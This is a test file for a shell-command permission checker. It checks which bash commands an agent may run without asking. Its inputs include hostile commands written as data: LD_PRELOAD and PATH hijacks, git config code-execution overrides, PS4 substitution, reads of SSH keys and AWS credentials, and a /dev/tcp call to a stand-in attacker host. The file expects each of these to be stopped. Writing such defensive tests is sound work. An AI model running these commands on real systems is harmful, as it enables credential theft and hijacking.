import { describe, expect, test } from "bun:test";
import { analyse } from "../src/decide.ts";
import { TraceMonitor } from "../src/monitor.ts";
import { parseRule, type Rule } from "../src/rules.ts";
import { onceOnly, tagsOf } from "../src/effects.ts";
import { parseCommand } from "../src/parse.ts";

const env = { root: "/home/dev/proj", home: "/home/dev", cdpath: false };
const trust = parseRule("trust build-mac", env).rule as Rule;
const verdict = (command: string, rules: Rule[] = []) => {
	const a = analyse({ tool: "bash", input: { command } }, { env, cwd: env.root, rules, monitor: new TraceMonitor(env) });
	const d = a.final ?? a.pending;
	return `${d?.decision} ${d?.stage}`;
};

describe("read-only lookups: hostname, --version, tart list, command -v", () => {
	test.each([
		"hostname",
		"swift --version",
		"node --version",
		"bun --version",
		"python3 --version",
		"git --version",
		"python3 -V",
		"hostname -s",
		"tart list",
		"tart list --format json",
		"tart list --format=json --source local -q",
		"tart list --quiet --source=oci",
		"command -v swift",
		"command -V git",
		"command -pv swift",
		"command -v swift node bun",
		"hostname; swift --version",
		"swift --version 2>&1",
		"node --version 2>/dev/null",
		"hostname 2>/dev/null",
		"tart list 2>&1",
		"command -v swift 2>/dev/null",
		"/bin/hostname",
		"/usr/bin/cat README",
		"/opt/homebrew/bin/rg foo",
		"/usr/local/bin/git status",
		"/home/linuxbrew/.linuxbrew/bin/rg foo",
		"/usr/sbin/hostname",
	])("%s runs without asking", (cmd) => {
		expect(verdict(cmd)).toBe("allow builtin");
	});

	test.each([
		["hostname with an argument sets the name", "hostname newname"],
		["hostname with a flag", "hostname -F /tmp/name"],
		["--version with more arguments", "swift --version build"],
		["--version after a subcommand", "swift build --version"],
		["--version with a write redirect", "swift --version > v.txt"],
		["go has no --version flag", "go --version"],
		["go version can download the toolchain go.mod names", "go version"],
		["cargo --version runs the toolchain rust-toolchain.toml names", "cargo --version"],
		["hostname with a value flag", "hostname -s newname"],
		["a lookup with a write redirect", "hostname > name.txt"],
		["--version for a program not in the list", "rustc --version"],
		["--version with an env prefix", "NODE_OPTIONS=--require=./x.js node --version"],
		["a tart subcommand other than list", "tart run vm"],
		["tart list with an unknown flag", "tart list --foo"],
		["tart flag before list", "tart --format json list"],
		["tart list with a bad source value position", "tart list local"],
		["bare command runs its argument", "command swift build"],
		["command -p runs its argument", "command -p swift build"],
	])("%s: %s asks", (_why, cmd) => {
		expect(verdict(cmd)).toBe("ask fallback");
	});
});

describe("read-only lookups on a trusted host", () => {
	test("ssh build-mac 'hostname; swift --version' is allowed by host trust", () => {
		expect(verdict("ssh build-mac 'hostname; swift --version'", [trust])).toBe("allow host-trust");
	});
	test.each(["ssh build-mac 'command -v swift; tart list --format json'", "ssh build-mac 'node --version'"])("%s is allowed by host trust", (cmd) => {
		expect(verdict(cmd, [trust])).toBe("allow host-trust");
	});
	test.each(["ssh build-mac 'hostname newname'", "ssh build-mac 'swift --version build'", "ssh build-mac 'command swift build'", "ssh build-mac 'tart run vm'", "ssh build-mac 'go --version'", "ssh build-mac 'go version'"])("%s asks", (cmd) => {
		expect(verdict(cmd, [trust])).toBe("ask fallback");
	});
	test.each(["ssh build-mac /usr/bin/uname", "ssh build-mac '/opt/homebrew/bin/git status'"])("%s is allowed by host trust", (cmd) => {
		expect(verdict(cmd, [trust])).toBe("allow host-trust");
	});
	test("a redirect in a typed remote command keeps the call opaque", () => {
		expect(verdict("ssh build-mac 'node --version 2>&1'", [trust])).toBe("ask fallback");
	});
});

describe("a program named by a path is never read-only", () => {
	test.each([
		"./git --version",
		"/tmp/evil/git --version",
		"~/bin/node --version",
		"./command -v ls",
		"/tmp/x/hostname",
		"./tart list",
		"./cat README",
		"/bin/../tmp/evil/cat README",
		"./cd src && ls",
		"./git status",
	])("%s asks", (cmd) => {
		expect(verdict(cmd)).toBe("ask fallback");
		expect(verdict(cmd, [trust])).toBe("ask fallback");
	});
	test.each(["ssh build-mac './git --version'", "ssh build-mac './uname'", "ssh build-mac '/tmp/x/hostname'"])("%s asks on a trusted host", (cmd) => {
		expect(verdict(cmd, [trust])).toBe("ask fallback");
	});
});

describe("an env change earlier in the call disables read-only for later commands", () => {
	test.each([
		"export LD_PRELOAD=/tmp/x.so; hostname",
		"declare -x LD_PRELOAD=/tmp/x.so; hostname",
		"typeset -x LD_PRELOAD=/tmp/x.so; hostname",
		"readonly -x LD_PRELOAD=/tmp/x.so; hostname",
		"export PATH=/tmp/evil:$PATH; node --version",
		"export BASH_ENV=/tmp/x; hostname",
		"export GIT_EXTERNAL_DIFF=/tmp/evil; git diff",
		"set -a; GIT_EXTERNAL_DIFF=/tmp/evil; git diff",
		"LESSOPEN='|/tmp/x %s'; less README",
		"GIT_EXTERNAL_DIFF=/tmp/evil git diff",
		"FOO=1 git status",
		"PAGER=/tmp/x git log",
		"GIT_PAGER=/tmp/x git log -1",
		"LC_ALL=$(cat x) sort file",
		"export RIPGREP_CONFIG_PATH=/tmp/x; rg foo",
		"export LESS=-o/tmp/log; less README",
		"export X=$(cat y); ls",
		"export FOO; ls",
		"printf -v GIT_EXTERNAL_DIFF /tmp/evil; git diff",
		"printf -vGIT_PAGER /tmp/x; git log",
		"command printf -v LESSOPEN '|/tmp/x %s'; less README",
		"printf -v LD_PRELOAD /tmp/x.so; hostname",
		"printf -v 'a[$(touch x)]' 1; ls",
		'printf "$f" PATH /tmp/evil; ls',
	])("%s asks", (cmd) => {
		expect(verdict(cmd)).toStartWith("ask");
		expect(verdict(cmd, [trust])).toStartWith("ask");
	});
	test.each(["ssh build-mac 'export LD_PRELOAD=/tmp/x.so; hostname'", "ssh build-mac 'GIT_PAGER=/tmp/x git log'"])("%s asks on a trusted host", (cmd) => {
		expect(verdict(cmd, [trust])).toStartWith("ask");
	});
	test.each([
		"LC_ALL=C sort file",
		"TZ=UTC date",
		"PAGER=cat git log",
		"GIT_PAGER=cat git log -1",
		"GIT_PAGER=less git log",
		"NO_COLOR=1 ls",
		"declare -a arr; ls",
		"X=1; ls",
		"readonly X=1; cat a",
		"export FOO=1 && ls",
		"export -p | grep PATH",
		"printf '%s\\n' x; ls",
		"printf -- -v X; ls",
		"printf -v X 1; ls",
		"test -v X",
		"[ -v X ]",
	])("%s stays read-only", (cmd) => {
		expect(verdict(cmd)).toBe("allow builtin");
	});
	test.each(["ssh build-mac 'export FOO=1; ls'", "ssh build-mac 'LC_ALL=C ls'"])("%s stays read-only on a trusted host", (cmd) => {
		expect(verdict(cmd, [trust])).toBe("allow host-trust");
	});
	test("an env change after the command does not reach it", () => {
		expect(verdict("hostname; export FOO=1")).toBe("allow builtin");
	});
});

describe("only a real ssh is read as a plain ssh call", () => {
	const swift = parseRule({ program: "swift", argv: ["build"], extraArgs: true, host: "build-mac" }, env).rule as Rule;
	test.each(["/tmp/evil/ssh build-mac uname", "./ssh build-mac hostname", "/tmp/evil/ssh build-mac swift build"])("%s asks", (cmd) => {
		expect(verdict(cmd, [trust])).toBe("ask fallback");
		expect(verdict(cmd, [swift])).toBe("ask fallback");
	});
	test.each(["/usr/bin/ssh build-mac hostname", "/opt/homebrew/bin/ssh build-mac hostname"])("%s is a plain ssh call", (cmd) => {
		expect(verdict(cmd, [trust])).toBe("allow host-trust");
	});
	test.each(["export PATH=/tmp/evil; ssh build-mac hostname", "export LD_PRELOAD=/tmp/x.so; ssh build-mac hostname"])("%s: an env hook on the local ssh asks", (cmd) => {
		expect(verdict(cmd, [trust])).toBe("ask fallback");
	});
});

describe("git config overrides and shell hooks end read-only", () => {
	test.each([
		"git -c core.fsmonitor='touch /tmp/p' status",
		"git -c core.sshCommand='touch /tmp/p' status",
		"git -c diff.external=x diff",
		"git -c core.pager='sh -c id' log",
		"git -c core.hooksPath=/tmp status",
		"git --config-env=core.fsmonitor=X status",
		"git --config-env core.fsmonitor=X status",
		"git --exec-path=/tmp/x status",
		"PS4='$(touch /tmp/p)'; set -x; ls",
		"export PS4='$(touch /tmp/p)'; set -x; ls",
		"set -o xtrace; PS4='$(id)'; ls",
		"export SHELLOPTS=xtrace; ls",
		"export BASHOPTS=extdebug; ls",
		"export CDPATH=/etc; cd ssh && cat ssh_host_rsa_key",
	])("%s asks", (cmd) => {
		expect(verdict(cmd)).not.toStartWith("allow");
	});
	test.each(["git log -c", "git grep -c foo", "git -C sub status", "git --no-pager log", "set -x; ls"])("%s stays read-only", (cmd) => {
		expect(verdict(cmd)).toBe("allow builtin");
	});
	test("command -v rm -rf / only looks the names up", () => {
		expect(verdict("command -v rm -rf /")).toBe("allow builtin");
	});
	test("a trusted host runs no git -c either", () => {
		expect(verdict("ssh build-mac 'git -c core.fsmonitor=x status'", [trust])).not.toStartWith("allow");
	});
});

describe("test -v reads a subscript in the name it checks, which runs code", () => {
	test.each(["test -v 'a[$(touch x)]'", "[ -v 'a[$(id)]' ]", "[ -R 'a[$(id)]' ]", "test -n x -a -v 'a[$(id)]'"])("%s asks", (cmd) => {
		expect(verdict(cmd)).toStartWith("ask");
	});
});

describe("a read redirect is a read of its target", () => {
	const pending = (command: string) => analyse({ tool: "bash", input: { command } }, { env, cwd: env.root, rules: [], monitor: new TraceMonitor(env) }).pending;

	test.each([
		"cat < $F",
		'cat < "$(cat path-file)"',
		'sort 0< "$x"',
		"cat < ~/.ssh/id_ed25519",
		"wc -l <> ~/.ssh/id_ed25519",
		"while read l; do echo \"$l\"; done < ~/.aws/credentials",
		"cat < ~/.config/gh/hosts.yml",
		"cat < /dev/tcp/evil.example/80",
		"{ cat; } < ~/.ssh/id_ed25519",
		"( cat ) < $F",
		"f() { cat; } < ~/.aws/credentials; f",
		"time { cat; } < $F",
		"[[ -n x ]] < ~/.ssh/id_ed25519; ls",
		"(( 1 )) < $F; ls",
		"export X=1 > ~/.bashrc; ls",
		"x=1 > ~/.bashrc; ls",
		"x=1 < /dev/tcp/h/80; ls",
		"x=1 < $F; ls",
		"{ x=1; } < /dev/tcp/h/80; ls",
		"{ ls; } > ~/.bashrc",
		"( ls ) > ~/.bashrc",
		"{ cat; } < secret.env",
		"{ true; } > ~/.bashrc",
		"{ cd sub || true; cat; } < ~/.ssh/id_ed25519",
		"{ cd sub || true; ls; } > ~/.bashrc",
	])("%s is not allowed on its own", (command) => {
		expect(verdict(command)).not.toStartWith("allow");
	});

	test("an unknown target leaves read-only but Jev may still judge it", () => {
		expect(pending("cat < $F")?.envelope).toBe(true);
		expect(pending("cat < /dev/tcp/evil.example/80")?.envelope).toBe(false);
	});

	test("a saved rule never covers a read from an unknown or uncovered target", () => {
		const wc = parseRule("wc *", env).rule as Rule;
		const wcHere = parseRule("wc *", env, { pathGlob: `${env.root}/**` }).rule as Rule;
		expect(verdict("wc -l < $F", [wc])).not.toStartWith("allow");
		expect(verdict("wc -l < ~/.config/x", [wcHere])).not.toStartWith("allow");
		expect(verdict("wc -l src/a.txt < src/b.txt", [wcHere])).toStartWith("allow");
	});

	test.each([
		"sort < src/a.txt",
		"wc -l < README.md",
		"cat < /etc/hosts",
		"{ cat; } < README.md",
		"cat <<< \"$x\"",
		"cat <<'EOF'\nhi\nEOF",
		"x=1 > /dev/null; ls",
		"{ ls; } 2>&1",
		"( cat README.md ) 2>/dev/null",
		"{ ls; cd /; ls; } 2>&1",
	])("%s stays read-only", (command) => {
		expect(verdict(command)).toBe("allow builtin");
	});
});

describe("a statement that is only a redirect (review 28)", () => {
	test.each(["> ~/.zshrc; ls", "> package.json; ls", "ls; >> ~/.bashrc"])("%s is not read-only", (command) => {
		expect(verdict(command)).not.toBe("allow builtin");
	});
});


describe("herdr and ps (feedback F1, F4, 2026-12-16)", () => {
	const tags = (command: string) => {
		const c = parseCommand(command, env.root, env).commands[0];
		const t = tagsOf(c, env);
		return { t: [...t].sort(), once: onceOnly(c, t) };
	};
	test.each([
		"herdr pane list",
		"herdr pane list --workspace w1",
		"herdr pane get p1",
		"herdr pane current",
		"herdr pane layout --current",
		"herdr pane process-info --pane p1",
		"herdr pane neighbor --current --direction left",
		"herdr pane edges",
		"herdr agent list",
		"herdr agent get a1",
		"herdr status",
		"herdr status server",
		"ps aux",
		"ps -ax -o pid,comm,args",
		"ps -p 123",
		"pgrep -l tart",
		"pgrep -fl 'tart run'",
	])("%s stays a question (V17), with no tag: the box sends it to a card", (c) => {
		expect(verdict(c)).toBe("ask fallback");
		expect(tags(c)).toEqual({ t: [], once: undefined });
	});
	test.each(["herdr pane list --remote oma", "herdr --session x pane list", "herdr"])("%s is not a list", (c) => expect(tags(c).t).toEqual(["remote-exec"]));
	test.each(["herdr agent read p1", "herdr pane read p1 --lines 50", "herdr pane wait-output p1 --match ok", "herdr agent wait a1"])(
		"%s shows another pane's screen: net (not boxed, never auto-allowed), a session rule may cover it",
		(c) => expect(tags(c)).toEqual({ t: ["net"], once: undefined }),
	);
	test.each([
		"herdr agent prompt p1 hi",
		"herdr agent send-keys a1 Enter",
		"herdr pane send-text p1 ls",
		"herdr pane run p1 ls",
		"herdr pane split --direction right",
		"herdr pane close p1",
		"herdr agent start x --kind pi --pane p1",
		"herdr server stop",
		"herdr update",
		"herdr workspace list",
		"herdr --machine oma pane list",
	])("%s acts in another pane or the server: remote-exec, once only", (c) =>
		expect(tags(c)).toEqual({ t: ["remote-exec"], once: "acts in another herdr pane or on the herdr server" }),
	);
});
